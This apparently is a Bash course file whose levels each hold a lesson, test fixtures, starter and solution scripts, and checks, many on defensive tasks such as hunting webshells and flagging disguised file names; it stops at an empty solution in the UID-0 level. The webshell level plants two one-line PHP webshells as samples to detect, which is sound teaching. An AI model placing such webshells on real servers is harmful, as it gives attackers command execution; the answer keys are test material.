- Each pattern ends with `)`.
- `;;` ends the lines that belong to it.
- `*)` on its own fits everything, so it goes last.
- `esac` ("case" backwards) marks the end.

## brief

The script is given a file name. Say what kind of file it is:

- ends in `.sh` or `.py`: `setup.sh is a script`
- ends in `.pdf` or `.docx`: `invoice.pdf is a document`
- anything else: `photo.png is unknown`

The first one is done for you.

## files

```args case=main
setup.sh
```

```args case=doc
invoice.pdf
```

```args case=word
letter.docx
```

```args case=other
photo.png
```

## starter

```bash starter
#!/bin/bash
case "$1" in
  *.sh|*.py)
    echo "$1 is a script"
    ;;
  # Add a pattern for documents, then one for everything else.
esac
```

## solution

```bash solution
#!/bin/bash
case "$1" in
  *.sh|*.py)
    echo "$1 is a script"
    ;;
  *.pdf|*.docx)
    echo "$1 is a document"
    ;;
  *)
    echo "$1 is unknown"
    ;;
esac
```

## hints

- Copy the three lines for scripts, and change the pattern to `*.pdf|*.docx)`.
- The pattern for "everything else" is `*)`.
- Every pattern needs its own `;;` at the end.

## debrief

A name only tells you what a file claims to be. Attackers send `invoice.pdf.sh` because people read the first ending and miss the last one. Your script does not fall for that: `*.sh` looks at the end of the name.

## check

- case main: A script
- case doc: A PDF
- case word: A Word document
- case other: Something else

@@@ level sh-06
title: Webshell hunt
act: 1
concepts: for loops, globs, case, grep -q, "$f"
read: bash-loops, bash-case

## learn

You know loops and `case`. The new part is asking `grep` a yes or no question.

`grep -q` prints nothing at all. It only tells `if` whether the text was found.

```file note.txt
Remember: buy milk
```

```bash run
if grep -q "milk" note.txt; then
  echo "note.txt mentions milk"
fi
```

There are no square brackets this time, because `if` is running a command and not a test.

Inside a loop, `continue` skips the rest of the lines and goes on to the next item. Use it once you have reported a file, so it is not reported twice.

## brief

Attackers who find an upload form try to plant a **webshell**: a script the web server will run. Check every file in `uploads/` (in the order the glob gives them):

- a name ending `.php`, `.phtml` or `.php5`: print `SUSPICIOUS <file> (php extension)`
- otherwise, content containing `<?php`: print `SUSPICIOUS <file> (php code inside)`

Then print `N suspicious of M files`. Some file names contain spaces, so quote `"$f"` everywhere.

## files

```file uploads/avatar.png
PNGfakeimagedata
```

```file uploads/shell.php
<?php system($_GET['cmd']); ?>
```

```file uploads/invoice.pdf
%PDF-1.4 fake invoice
```

```file uploads/logo.jpg
GIF89a<?php eval($_POST['x']); ?>
```

```file "uploads/holiday photo.jpg" case=spaced
JPEGfake
```

```file "uploads/my notes.phtml" case=spaced
<html>notes</html>
```

```file uploads/readme.txt case=spaced
Upload <?php files are blocked by the WAF, honest.
```

```remove uploads/shell.php case=spaced
```

## starter

```bash starter
#!/bin/bash
suspicious=0
total=0
for f in uploads/*; do
  total=$((total + 1))
  case "$f" in
    *.php)
      echo "SUSPICIOUS $f (php extension)"
      suspicious=$((suspicious + 1))
      continue
      ;;
  esac
  # 1. Add the .phtml and .php5 endings to the pattern above.
  # 2. Here, use grep -q to look for '<?php' inside the file.
done
echo "$suspicious suspicious of $total files"
```

## solution

```bash solution
#!/bin/bash
suspicious=0
total=0
for f in uploads/*; do
  total=$((total + 1))
  case "$f" in
    *.php|*.phtml|*.php5)
      echo "SUSPICIOUS $f (php extension)"
      suspicious=$((suspicious + 1))
      continue
      ;;
  esac
  if grep -q '<?php' "$f"; then
    echo "SUSPICIOUS $f (php code inside)"
    suspicious=$((suspicious + 1))
  fi
done
echo "$suspicious suspicious of $total files"
```

## hints

- Join patterns with `|`: `*.php|*.phtml|*.php5)`.
- `grep -q pattern "$f"` prints nothing; it just succeeds when the pattern is found, so it fits straight into `if`.
- Put the pattern `<?php` in single quotes so the shell leaves it alone.
- When the text is found, print the `(php code inside)` line and add one to `suspicious`, just as the `case` part does.

## debrief

`logo.jpg` is the dangerous one: a valid image header followed by PHP. Checking extensions alone misses it, and so do many upload filters. Real defences store uploads outside the web root, rename them, and never let the server execute them.

## check

- case main: The uploads folder
- case spaced: Names with spaces

@@@ level sh-54
title: Fill the disk
act: 2
concepts: while loops, $(( ))
read: bash-loops, bash-arithmetic

## learn

A `for` loop goes through a list. A `while` loop keeps going **for as long as a test is true**.

```bash run
WATER=10
while [ "$WATER" -gt 0 ]; do
  echo "$WATER litres left"
  WATER=$((WATER - 4))
done
echo "empty"
```

Something inside the loop has to change, or it never ends. Here, `WATER` gets smaller each time. Sums go inside `$(( ))`.

## brief

A log grows by the same amount every day. The script gets two numbers: how much space is free, and how much the log grows in a day.

Print what is left after each day, for as long as another whole day **fits**. For `10 3`:

```text
day 1: 7 left
day 2: 4 left
day 3: 1 left
full after 3 days
```

## files

```args case=main
10
3
```

```args case=exact
8
4
```

```args case=never
2
5
```

## starter

```bash starter
#!/bin/bash
FREE=$1
GROWTH=$2
DAY=0

# While FREE is at least GROWTH: take a day's growth away and print what is left.

echo "full after $DAY days"
```

## solution

```bash solution
#!/bin/bash
FREE=$1
GROWTH=$2
DAY=0

while [ "$FREE" -ge "$GROWTH" ]; do
  FREE=$((FREE - GROWTH))
  DAY=$((DAY + 1))
  echo "day $DAY: $FREE left"
done

echo "full after $DAY days"
```

## hints

- "At least" is `-ge`, so the loop starts `while [ "$FREE" -ge "$GROWTH" ]; do`.
- Inside, change `FREE` and `DAY` first, then print them.
- `DAY=$((DAY + 1))` adds one.

## debrief

A full disk stops a server from writing logs, and sometimes from working at all. Attackers know this too: filling a disk is a cheap way to hide.

## check

- case main: 10 free, 3 a day
- case exact: The last day fits exactly
- case never: Not even one day fits

@@@ level sh-21
title: Countdown
act: 2
concepts: arithmetic, for (( )), if, %
read: bash-arithmetic, bash-loops

## learn

A `for` loop can count. Inside `(( ))`, say where to start, when to stop and how to move on.

```bash run
for ((n = 1; n <= 6; n++)); do
  if ((n % 3 == 0)); then
    echo "$n: every third one"
  else
    echo "$n"
  fi
done
```

`n++` adds one and `n--` takes one away. `%` gives the remainder of a division, so `n % 3 == 0` is true when 3 divides `n` exactly.

`[[ $x =~ ^[0-9]+$ ]]` is true when `x` is digits from start to end.

## brief

A server restarts in `$1` minutes. Print one line per minute, counting **down** to 1, then `restart`.

- minutes that divide by 5: `15 minutes left`
- the last three: `3!`, `2!`, `1!`
- any other minute: just the number

If the argument is missing or is not a whole number, print `usage: main.sh MINUTES` and exit with status 2.

## files

```args case=main
7
```

```args case=long
15
```

```args case=word
soon
```

## starter

```bash starter
#!/bin/bash
minutes=$1
for ((m = 1; m <= minutes; m++)); do
  echo "$m"
done
```

## solution

```bash solution
#!/bin/bash
minutes=$1
if [[ ! $minutes =~ ^[0-9]+$ ]]; then
  echo "usage: main.sh MINUTES"
  exit 2
fi
for ((m = minutes; m > 0; m--)); do
  if ((m <= 3)); then
    echo "$m!"
  elif ((m % 5 == 0)); then
    echo "$m minutes left"
  else
    echo "$m"
  fi
done
echo "restart"
```

## hints

- `for ((m = minutes; m > 0; m--))` counts down.
- Inside `(( ))` you can write `m % 5 == 0` with no dollar sign.
- `[[ $minutes =~ ^[0-9]+$ ]]` is true for digits only. An empty value fails too.
- `exit 2` stops the script. By custom, 2 means "you called this wrongly".

## debrief

Check the input, then do the work. `(( ))` only handles whole numbers, which is why the check matters: a word inside it is treated as a variable name, not an error.

## check

- case main: Seven minutes
- case long: Fifteen minutes
- case word: Not a number
- exit word 2

@@@ level sh-55
title: Neat columns
act: 2
concepts: printf, while read
read: bash-basics, bash-loops

## learn

`printf` prints text with gaps in it, and fills each gap from the words that follow. `%s` is for text and `%d` is for a whole number.

```bash run
printf "%s costs %d\n" tea 2
printf "%-8s|%4d\n" tea 2
printf "%-8s|%4d\n" coffee 13
```

A number sets the width. `%-8s` starts on the left and fills 8 characters. `%4d` is pushed to the right of 4.

`printf` does not start a new line by itself, so end with `\n`.

## brief

`disks.txt` holds a server and how full it is. Print a table: the server on the left in **10** characters, and the number on the right in **3**, followed by a percent sign:

```text
web01       9%
db02       81%
mail01    100%
```

## files

```file disks.txt
web01 9
db02 81
mail01 100
```

```file disks.txt case=long
fileserver 7
a 55
```

## starter

```bash starter
#!/bin/bash
while read -r HOST USED; do
  echo "$HOST $USED%"
done < disks.txt
```

## solution

```bash solution
#!/bin/bash
while read -r HOST USED; do
  printf "%-10s%3d%%\n" "$HOST" "$USED"
done < disks.txt
```

## hints

- Swap the `echo` for a `printf`.
- The two gaps are `%-10s` and `%3d`.
- To print a real percent sign, write it twice: `%%`.

## debrief

Never write `printf "$TEXT"`. If the text has a `%` in it, `printf` will try to fill it. Write `printf "%s\n" "$TEXT"`.

## check

- case main: Three servers
- case long: A name that fills the column

@@@ level sh-22
title: Sort the inbox
act: 2
concepts: case, glob patterns, counters
read: bash-tests, bash-loops

## learn

`case` tries patterns from top to bottom and stops at the **first** one that fits. Use `|` between patterns that share an answer.

```bash run
cats=0
for pet in Tom.CAT rex.dog kit.cat; do
  case ${pet,,} in
    *.cat | *.kitten) ((cats++)) ;;
    *) echo "not a cat: $pet" ;;
  esac
done
echo "$cats cats"
```

`${pet,,}` is the value in small letters, so capitals do not matter. `((cats++))` adds one. Put the most particular patterns first.

## brief

`inbox.txt` lists file names, one per line. Count each kind with a `case` statement:

- `scripts`: `.sh`, `.ps1`, `.py`
- `archives`: `.zip`, `.gz`, `.7z`
- `documents`: `.pdf`, `.docx`, `.xlsx`
- `suspicious`: a document name followed by a script or `.exe` ending, such as `invoice.pdf.exe`
- `other`: the rest

Endings can be in capitals. Print all five lines in that order:

```text
scripts 2
archives 1
documents 2
suspicious 1
other 1
```

## files

```file inbox.txt
backup.sh
notes.txt
Invoice.PDF
invoice.pdf.exe
logs.tar.gz
scan.py
rota.xlsx
```

```file inbox.txt case=tricky
Report.docx.PS1
setup.exe
photo.zip.sh
pdf
a.7z
b.pdf.sh
.zip
```

## starter

```bash starter
#!/bin/bash
scripts=0
while read -r name; do
  case $name in
    *.sh) ((scripts++)) ;;
  esac
done < inbox.txt
echo "scripts $scripts"
```

## solution

```bash solution
#!/bin/bash
scripts=0 archives=0 documents=0 suspicious=0 other=0
while read -r name; do
  case ${name,,} in
    *.pdf.exe | *.pdf.sh | *.pdf.ps1 | *.pdf.py | \
    *.docx.exe | *.docx.sh | *.docx.ps1 | *.docx.py | \
    *.xlsx.exe | *.xlsx.sh | *.xlsx.ps1 | *.xlsx.py) ((suspicious++)) ;;
    *.sh | *.ps1 | *.py) ((scripts++)) ;;
    *.zip | *.gz | *.7z) ((archives++)) ;;
    *.pdf | *.docx | *.xlsx) ((documents++)) ;;
    *) ((other++)) ;;
  esac
done < inbox.txt
echo "scripts $scripts"
echo "archives $archives"
echo "documents $documents"
echo "suspicious $suspicious"
echo "other $other"
```

## hints

- `${name,,}` is the name in lower case.
- One branch can take several patterns: `*.zip | *.gz | *.7z)`.
- `case` stops at the first match, so put the most specific pattern first.
- `*.pdf.exe | *.pdf.sh | ...` works, if a little long.
- `*)` at the end catches everything else.

## debrief

A double ending is an old trick: many desktops hide the last part, so `invoice.pdf.exe` shows as `invoice.pdf`. Checking the final ending only would have missed the point.

## check

- case main: A normal inbox
- case tricky: Capitals, doubles and names with no ending
- require /case\s/: Use a case statement.

@@@ level sh-23
title: Line them up
act: 2
concepts: arrays, "${a[@]}", ${#a[@]}
read: bash-arrays

## learn

An **array** holds many values under one name. `"$@"` is every argument the script was given.

```bash run
set -- red "dark blue" green
colours=("$@")
echo "${#colours[@]} colours, first is ${colours[0]}"
for i in "${!colours[@]}"; do
  echo "$i is ${colours[i]}"
done
colours+=(pink)
echo "last is ${colours[-1]}"
```

`${#colours[@]}` counts the items and `"${!colours[@]}"` gives their numbers, starting at 0. `+=( )` adds one to the end. Keep the double quotes, or `dark blue` splits in two.

## brief

The script receives host names as arguments. Some contain spaces, so quoting matters. Using an array, print:

1. `count: N`
2. `first: X` and `last: X`
3. each host on its own line, numbered from 1, as `1) web01`
4. `reversed:` and the hosts in reverse order, joined with commas

With no arguments, print only `count: 0`.

## files

```args case=main
web01
db server
cam07
```

```args case=single
only one
```

```args case=none
```

## starter

```bash starter
#!/bin/bash
hosts=($@)
echo "count: ${#hosts[@]}"
```

## solution

```bash solution
#!/bin/bash
hosts=("$@")
echo "count: ${#hosts[@]}"
((${#hosts[@]})) || exit 0
echo "first: ${hosts[0]}"
echo "last: ${hosts[-1]}"
for i in "${!hosts[@]}"; do
  echo "$((i + 1))) ${hosts[i]}"
done
reversed=()
for ((i = ${#hosts[@]} - 1; i >= 0; i--)); do
  reversed+=("${hosts[i]}")
done
joined=$(printf ',%s' "${reversed[@]}")
echo "reversed: ${joined:1}"
```

## hints

- `hosts=($@)` splits `db server` in two. `hosts=("$@")` keeps each argument whole.
- `${hosts[0]}` is the first item and `${hosts[-1]}` the last.
- `"${!hosts[@]}"` gives the positions: 0, 1, 2.
- `reversed+=("$host")` adds to the end of a list. Loop over the positions from the last to 0.
- `printf ',%s' "${reversed[@]}"` puts a comma before every item. `${joined:1}` drops the first one.

## debrief

`"${array[@]}"`, with the quotes, is the only form that keeps each item whole. Almost every bug with spaces in file names is a missing pair of quotes around it.

## check

- case main: Three hosts, one with a space
- case single: Just one
- case none: No arguments

@@@ level sh-56
title: One box per name
act: 2
concepts: declare -A, associative arrays
read: bash-arrays

## learn

A normal array counts its items 0, 1, 2. An **associative array** uses names instead. Make one with `declare -A`.

```bash run
declare -A COUNT
for PET in cat dog cat; do
  COUNT[$PET]=$((COUNT[$PET] + 1))
done
echo "cats: ${COUNT[cat]}"
echo "dogs: ${COUNT[dog]}"
```

A name that has not been used yet counts as 0 in a sum. `"${!COUNT[@]}"` gives you all the names, in no useful order, so sort them.

## brief

Each line of `sizes.txt` is a user and the size of a file they own. Add the sizes up for each user, and print the totals in alphabetical order:

```text
ana 150
ben 20
```

## files

```file sizes.txt
ben 20
ana 100
ana 50
```

```file sizes.txt case=more
zoe 5
cat 1
zoe 5
dan 300
cat 2
zoe 5
```

## starter

```bash starter
#!/bin/bash
declare -A TOTAL

while read -r USER SIZE; do
  echo "$USER $SIZE"
done < sizes.txt

for USER in "${!TOTAL[@]}"; do
  echo "$USER ${TOTAL[$USER]}"
done | sort
```

## solution

```bash solution
#!/bin/bash
declare -A TOTAL

while read -r USER SIZE; do
  TOTAL[$USER]=$((TOTAL[$USER] + SIZE))
done < sizes.txt

for USER in "${!TOTAL[@]}"; do
  echo "$USER ${TOTAL[$USER]}"
done | sort
```

## hints

- Only the line inside the first loop needs to change.
- The new total is the old total plus `SIZE`.
- `TOTAL[$USER]=$((TOTAL[$USER] + SIZE))`

## debrief

Forget `declare -A` and Bash makes a normal array, where every name counts as 0. All your totals land in one box.

## check

- case main: Two users
- case more: Three users, mixed up

@@@ level sh-24
title: Settings file
act: 2
concepts: while read, IFS, skipping lines
read: bash-loops, bash-tests

## learn

To read a line and cut it at the **first** `=`, use these two:

```bash run
line="colour=red=ish"
echo "${line%%=*}"
echo "${line#*=}"
if [[ $line == colour* ]]; then echo "it is a colour"; fi
```

`${line%%=*}` cuts from the first `=` to the end, which leaves the name. `${line#*=}` cuts up to the first `=`, which leaves the value.

In `[[ ]]`, `==` can use `*` as a wildcard. `continue` goes straight to the next turn of a loop.

## brief

Read `app.conf`, which holds `key=value` lines. Ignore blank lines and lines that start with `#`. Values may contain `=`.

Print each setting as `key -> value`, except that any key containing `password`, `token` or `secret` prints `key -> ********`. Finish with `N settings, M hidden`.

Do not use `source`: it would run whatever is in the file.

## files

```file app.conf
# web front end
host=web01
port=8080

db_password=hunter2
start=./run --mode=fast
api_token=abc=123
```

```file app.conf case=small
#port=1
name=
```

## starter

```bash starter
#!/bin/bash
total=0
while read -r line; do
  echo "$line"
done < app.conf
```

## solution

```bash solution
#!/bin/bash
total=0 hidden=0
while IFS= read -r line; do
  [[ -z $line || $line == \#* ]] && continue
  key=${line%%=*}
  value=${line#*=}
  if [[ $key =~ password|token|secret ]]; then
    value='********'
    ((hidden++))
  fi
  ((total++))
  echo "$key -> $value"
done < app.conf
echo "$total settings, $hidden hidden"
```

## hints

- `continue` skips to the next line.
- `[[ $line == \#* ]]` matches a comment line.
- `${line%%=*}` is everything before the **first** `=`. `${line#*=}` is everything after it.
- `[[ $key =~ password|token|secret ]]` tests for any of the three.
- Quote the stars, or Bash may swap them for file names.

## debrief

Reading a file as data is safe. `source app.conf` is not: a line such as `x=$(some command)` would run with your permissions. Masking secrets in output keeps them out of logs and screenshots.

## check

- case main: Comments, blanks and secrets
- case small: An empty value
- forbid /(^|\s)(source|\.)\s+\S*app\.conf/m: Do not run the settings file. Read it line by line.

@@@ level sh-57
title: If nothing is given
act: 2
concepts: ${1:-default}, [ -z ]
read: bash-strings, bash-tests

## learn

`${NAME:-value}` gives you the variable, or the value after `:-` if the variable is empty or was never set.

```bash run
CITY=""
echo "Weather for ${CITY:-London}"
CITY=Leeds
echo "Weather for ${CITY:-London}"
```

It does not change the variable. To keep the result, store it: `CITY=${CITY:-London}`.

`[ -z "$CITY" ]` is the other way to ask: it is true when the text is empty.

## brief

The script takes a host, a port and a time limit. Only the host is needed. The port is `443` and the limit is `10` if they are not given.

```text
checking web01 on port 443 for 10s
```

With no host, print `usage: main.sh HOST [PORT] [SECONDS]` and exit with status 2.

## files

```args case=main
web01
```

```args case=all
db02
5432
30
```

```args case=none
```

## starter

```bash starter
#!/bin/bash
HOST=$1
PORT=$2
LIMIT=$3

echo "checking $HOST on port $PORT for ${LIMIT}s"
```

## solution

```bash solution
#!/bin/bash
HOST=$1
PORT=${2:-443}
LIMIT=${3:-10}

if [ -z "$HOST" ]; then
  echo "usage: main.sh HOST [PORT] [SECONDS]"
  exit 2
fi

echo "checking $HOST on port $PORT for ${LIMIT}s"
```

## hints

- `$2` with a default is `${2:-443}`.
- Check the host before you print: `if [ -z "$HOST" ]; then`.
- `exit 2` stops the script with that status.

## debrief

`rm -rf "$DIR"/*` with an empty `DIR` means `rm -rf /*`. Checking for an empty variable is not fussiness.

## check

- case main: Only a host
- case all: All three
- case none: Nothing at all
- exit none 2

@@@ level sh-25
title: Cut and trim
act: 2
concepts: ${v##}, ${v%}, ${v/}, substrings
read: bash-strings

## learn

Bash can cut up text without any other command. `#` cuts from the front and `%` cuts from the back. Doubled, they cut as **much** as they can.

```bash run
song=music/live/blue.moon.mp3
echo "${song##*/}"
echo "${song%/*}"
name=${song##*/}
echo "${name%.*} and ${name##*.}"
echo "${name:0:4} ${name^^}"
```

`${name:0:4}` is 4 characters, starting at the first. `^^` makes capitals.

## brief

`paths.txt` lists full paths to evidence files. For each one, print the parts separated by ` | `:

1. the folder
2. the file name without its last ending
3. the last ending in upper case, or `NONE` if there is no ending
4. the first 8 characters of the file name

```text
/cases/0042 | disk.image | GZ | disk.ima
```

Do it with Bash parameter expansion only, not `basename`, `sed`, `cut` or `awk`.

## files

```file paths.txt
/cases/0042/disk.image.gz
/cases/0042/notes
/srv/evidence.old/memory.raw
```

```file paths.txt case=more
/a/b.c/d
/x/y/longfilename.tar
```

## starter

```bash starter
#!/bin/bash
while read -r path; do
  folder=${path%/*}
  echo "$folder"
done < paths.txt
```

## solution

```bash solution
#!/bin/bash
while IFS= read -r path; do
  folder=${path%/*}
  file=${path##*/}
  stem=${file%.*}
  ending=NONE
  if [[ $file == *.* ]]; then
    ending=${file##*.}
    ending=${ending^^}
  fi
  echo "$folder | $stem | $ending | ${file:0:8}"
done < paths.txt
```

## hints

- `#` cuts from the front and `%` from the back. Doubled, they cut as much as they can.
- `${path##*/}` leaves the file name.
- `${file%.*}` drops the last ending. With no dot, it changes nothing.
- `${ending^^}` is upper case, and `${file:0:8}` is the first eight characters.

## debrief

Parameter expansion runs inside Bash, so there is no new process for each line. Over a hundred thousand paths, that turns minutes into seconds.

## check

- case main: Three kinds of path
- case more: A dot in the folder name
- forbid /\b(basename|dirname|sed|awk|cut|python3?|perl)\b/: Use parameter expansion only.

@@@ level sh-58
title: Keep it local
act: 2
concepts: functions, local, $( )
read: bash-functions

## learn

Variables in a Bash function are shared with the whole script, unless you mark them `local`.

```bash run
NAME=ana
greet() {
  local NAME=$1
  echo "hello $NAME"
}
greet ben
echo "still $NAME"
```

A function hands back text by printing it. Catch that with `$( )`: `TEXT=$(greet ben)`.

## brief

`percent` works out a share, but it breaks the rest of the script by changing `TOTAL`. Finish the function so that it:

- keeps its own variables to itself
- prints the share as a whole number, such as `25`

Then the script prints:

```text
web01 25%
db02 50%
total is still 200
```

## starter

```bash starter
#!/bin/bash
TOTAL=200

percent() {
  PART=$1
  TOTAL=$((PART * 100 / TOTAL))
  echo "$TOTAL"
}

for ROW in "web01 50" "db02 100"; do
  read -r HOST COUNT <<< "$ROW"
  percent "$COUNT"
  echo "$HOST"
done
echo "total is still $TOTAL"
```

## solution

```bash solution
#!/bin/bash
TOTAL=200

percent() {
  local PART=$1
  local SHARE=$((PART * 100 / TOTAL))
  echo "$SHARE"
}

for ROW in "web01 50" "db02 100"; do
  read -r HOST COUNT <<< "$ROW"
  echo "$HOST $(percent "$COUNT")%"
done
echo "total is still $TOTAL"
```

## hints

- Give the answer a name of its own, such as `SHARE`, and put `local` in front of it.
- `$(percent "$COUNT")` puts what the function prints into your text.

## debrief

Multiply before you divide. Bash drops the remainder, so `PART / TOTAL * 100` would be 0 every time.

## check

- case main: Two servers and an unharmed total
- require /\blocal\b/: Use local.

@@@ level sh-26
title: Did it work?
act: 2
concepts: exit status, ||, &&, >&2
read: bash-errors, bash-functions

## learn

Every command ends with a number: 0 for success, anything else for failure. A function sets its own with `return`.

```bash run
is_open() {
  if [[ $1 == shop ]]; then
    return 0
  fi
  echo "$1 is shut" >&2
  return 1
}
is_open shop && echo "go in"
is_open bank || echo "come back tomorrow"
```

`&&` runs the next command if the first worked, and `||` runs it if it failed. `>&2` sends a message to **standard error**, the separate channel for problems.

## brief

Every command reports success (`0`) or failure (anything else). Write the function `check_file PATH`:

- prints `ok PATH` and returns 0 if the file exists and is not empty
- prints `empty PATH` and returns 1 if it exists but has nothing in it
- prints `missing PATH` to **standard error** and returns 2 if it is not there

Then check `a.log`, `b.log` and `c.log` in that order. At the end print `N problems`, and make the script itself exit with status 1 if there were any.

## files

```file a.log
started
```

```file b.log nonl
```

```file b.log case=fine
ready
```

```file c.log case=fine
ready
```

## starter

```bash starter
#!/bin/bash
check_file() {
  echo "ok $1"
}

problems=0
for file in a.log b.log c.log; do
  check_file "$file"
done
echo "$problems problems"
```

## solution

```bash solution
#!/bin/bash
check_file() {
  if [[ ! -e $1 ]]; then
    echo "missing $1" >&2
    return 2
  elif [[ ! -s $1 ]]; then
    echo "empty $1"
    return 1
  fi
  echo "ok $1"
}

problems=0
for file in a.log b.log c.log; do
  check_file "$file" || problems=$((problems + 1))
done
echo "$problems problems"
((problems == 0))
```

## hints

- `-e` asks whether a path exists. `-s` asks whether it has any content.
- `return 2` sets a function's exit status.
- `check_file "$file" || problems=$((problems + 1))` counts failures.
- `>&2` sends a message to standard error.
- A script ends with the status of its last command, or use `exit 1`.

## debrief

Other tools rely on your exit status: `cron`, CI jobs and `&&` chains only see that number. Error text goes to standard error so that it never mixes with data in a pipe.

## check

- case main: One fine, one empty, one missing
- case fine: All present
- exit main 1

@@@ level sh-59
title: Rush hour
act: 3
concepts: cut, sort, uniq -c, pipes
read: bash-pipes, bash-awk

## brief

`auth.log` has one failed login on each line, starting with the date and time. Count the failures in each **hour**, and print the hours in time order:

```text
02 4
09 1
14 2
```

Every line is from the same day.

## files

```file auth.log
2025-03-14 02:10:01 failed root 203.0.113.9
2025-03-14 02:10:03 failed root 203.0.113.9
2025-03-14 02:10:04 failed admin 203.0.113.9
2025-03-14 02:59:59 failed admin 203.0.113.9
2025-03-14 09:14:40 failed ana 10.0.0.5
2025-03-14 14:02:12 failed ben 10.0.0.7
2025-03-14 14:02:50 failed ben 10.0.0.7
```

```file auth.log case=evening
2025-03-14 00:00:00 failed 09:00 10.0.0.5
2025-03-14 21:15:09 failed cat 10.0.0.5
2025-03-14 23:15:21 failed cat 10.0.0.5
2025-03-14 23:15:30 failed cat 10.0.0.5
```

## starter

```bash starter
#!/bin/bash
cut -c1-10 auth.log
```

## solution

```bash solution
#!/bin/bash
cut -c12-13 auth.log | sort | uniq -c | awk '{print $2, $1}'
```

## hints

- `cut -c12-13` keeps characters 12 and 13. Count along the line: that is the hour.
- `sort | uniq -c` counts equal lines, but puts the number first.
- `awk '{print $2, $1}'` swaps the two columns.

## debrief

People log in when they are at work. A pile of failures at two in the morning is worth five minutes of your time, even if every one of them failed.

## check

- case main: A busy night
- case evening: Midnight, and an odd user name

@@@ level sh-07
title: Bytes per IP
act: 3
concepts: awk arrays, END blocks, sort -k
read: bash-awk

## brief

A data leak often shows up as one client downloading far more than anyone else. In the web server's `access.log`, field 1 is the client IP and field 10 is the response size in bytes.

Total the bytes per IP and print every IP with its total, largest first:

```text
203.0.113.77 4483244
10.0.4.20 5120
```

Some responses have `-` as their size (no body): count those as 0.

## files

```file access.log
10.0.4.20 - - [14/Mar/2025:02:32:10 +0000] "GET /dashboard HTTP/1.1" 200 5120
203.0.113.77 - - [14/Mar/2025:02:28:00 +0000] "GET / HTTP/1.1" 200 1043
203.0.113.77 - - [14/Mar/2025:02:28:05 +0000] "GET /admin/backup.zip HTTP/1.1" 200 4482201
198.51.100.23 - - [14/Mar/2025:02:29:00 +0000] "GET /wp-login.php HTTP/1.1" 404 162
198.51.100.23 - - [14/Mar/2025:02:29:01 +0000] "HEAD /wp-admin/ HTTP/1.1" 301 -
```

```file access.log case=busy
192.0.2.10 - - [15/Mar/2025:10:00:00 +0000] "GET /a HTTP/1.1" 200 100
192.0.2.11 - - [15/Mar/2025:10:00:01 +0000] "GET /b HTTP/1.1" 200 900
192.0.2.10 - - [15/Mar/2025:10:00:02 +0000] "GET /c HTTP/1.1" 200 850
192.0.2.12 - - [15/Mar/2025:10:00:03 +0000] "GET /d HTTP/1.1" 304 -
192.0.2.11 - - [15/Mar/2025:10:00:04 +0000] "GET /e HTTP/1.1" 200 1
```

## starter

```bash starter
#!/bin/bash
awk '{ bytes[$1] += $10 } END { for (ip in bytes) print ip, bytes[ip] }' access.log
```

## solution

```bash solution
#!/bin/bash
awk '{ size = ($10 == "-") ? 0 : $10; bytes[$1] += size }
     END { for (ip in bytes) print ip, bytes[ip] }' access.log | sort -k2,2nr -k1,1
```

## hints

- In awk, `bytes[$1] += $10` adds the size to that IP's running total; the `END` block runs after the last line.
- `for (ip in bytes)` visits the IPs in no particular order, so sort afterwards: `sort -k2,2nr`.
- `($10 == "-") ? 0 : $10` picks 0 for a dash.
- Break ties by IP so the order is always the same: add `-k1,1`.

## debrief

awk treats `-` as 0 when you add it, so the starter happens to get the totals right, but relying on that hides real data problems. The unsorted output is the real bug: awk's `for (key in array)` order is not defined, and differs between awk versions.

## check

- case main: The sample log
- case busy: Another hour

@@@ level sh-08
title: Redact
act: 3
concepts: sed, regular expressions, s///g
read: bash-sed

## brief

Before a support ticket is shared with a vendor, personal data has to go. Use `sed` to print `ticket.txt` with:

- every IPv4 address replaced by `x.x.x.x`
- every email address replaced by `[email]`

`sed -E 's/pattern/replacement/g'` replaces every match on each line (`-E` turns on modern regex syntax). Two substitutions can share one sed: separate them with `;`.

## files

```file ticket.txt
Ticket 4471: user ana.ruiz@kestrel.example reports lockouts.
Source addresses: 203.0.113.9, 198.51.100.23 and 10.0.4.20.
Escalated by j.lee@kestrel.example to soc-team@kestrel.example.
Firmware v2.10.3 on the VPN appliance.
```

```file ticket.txt case=tricky
Contact: first.last+alerts@sub.example.co.uk (backup: ops@example.org)
Hosts 192.168.0.1/24 and 8.8.8.8:53 were contacted.
Build 1.2.3 is not an address.
```

## starter

```bash starter
#!/bin/bash
sed -E 's/[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+/x.x.x.x/' ticket.txt
```

## solution

```bash solution
#!/bin/bash
sed -E 's/[0-9]{1,3}(\.[0-9]{1,3}){3}/x.x.x.x/g; s/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}/[email]/g' ticket.txt
```

## hints

- Without `g` at the end, `s///` only replaces the first match on each line.
- An IPv4 address is 1 to 3 digits, then three more groups of a dot and 1 to 3 digits: `[0-9]{1,3}(\.[0-9]{1,3}){3}`.
- An email is `name@domain.tld`: `[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}`.
- A version number such as `2.10.3` has only three parts, so it should survive.

## debrief

Regex redaction is a safety net, not a guarantee: it misses IPv6, names, and anything in an unexpected format. Treat redacted output as "less sensitive", never "clean".

## check

- case main: The sample ticket
- case tricky: Plus addressing, ports and versions

@@@ level sh-09
title: Root twins
act: 3
concepts: awk -F, /etc/passwd fields
read: bash-awk, linux-accounts

## brief

A classic backdoor is a second account with **UID 0**: it is root under another name. The disk image of a suspect server is mounted at `image/`. Read `image/etc/passwd` (fields separated by `:` are name, password, UID, GID, comment, home, shell) and print:

1. every account other than `root` with UID 0: `UID 0: toor`
2. every account whose shell lets it log in (anything except `/usr/sbin/nologin`, `/sbin/nologin` and `/bin/false`): `login: bob /bin/bash`

Print all the UID 0 lines first, then the login lines, each in file order.

## files

```file image/etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
toor:x:0:0::/root:/bin/sh
deploy:x:1001:1001:Deploy user:/home/deploy:/bin/bash
backup:x:34:34:backup:/var/backups:/bin/false
ana:x:1002:1002:Ana Ruiz:/home/ana:/bin/zsh
```

```file image/etc/passwd case=quiet
root:x:0:0:root:/root:/bin/bash
sshd:x:110:65534::/run/sshd:/sbin/nologin
svc:x:999:999::/opt/svc:/bin/false
```

## starter

```bash starter
#!/bin/bash
# -F: splits each line on colons, so $1 is the name and $3 the UID.
awk -F: '{print $1, $3, $7}' image/etc/passwd
```

## solution

```bash solution
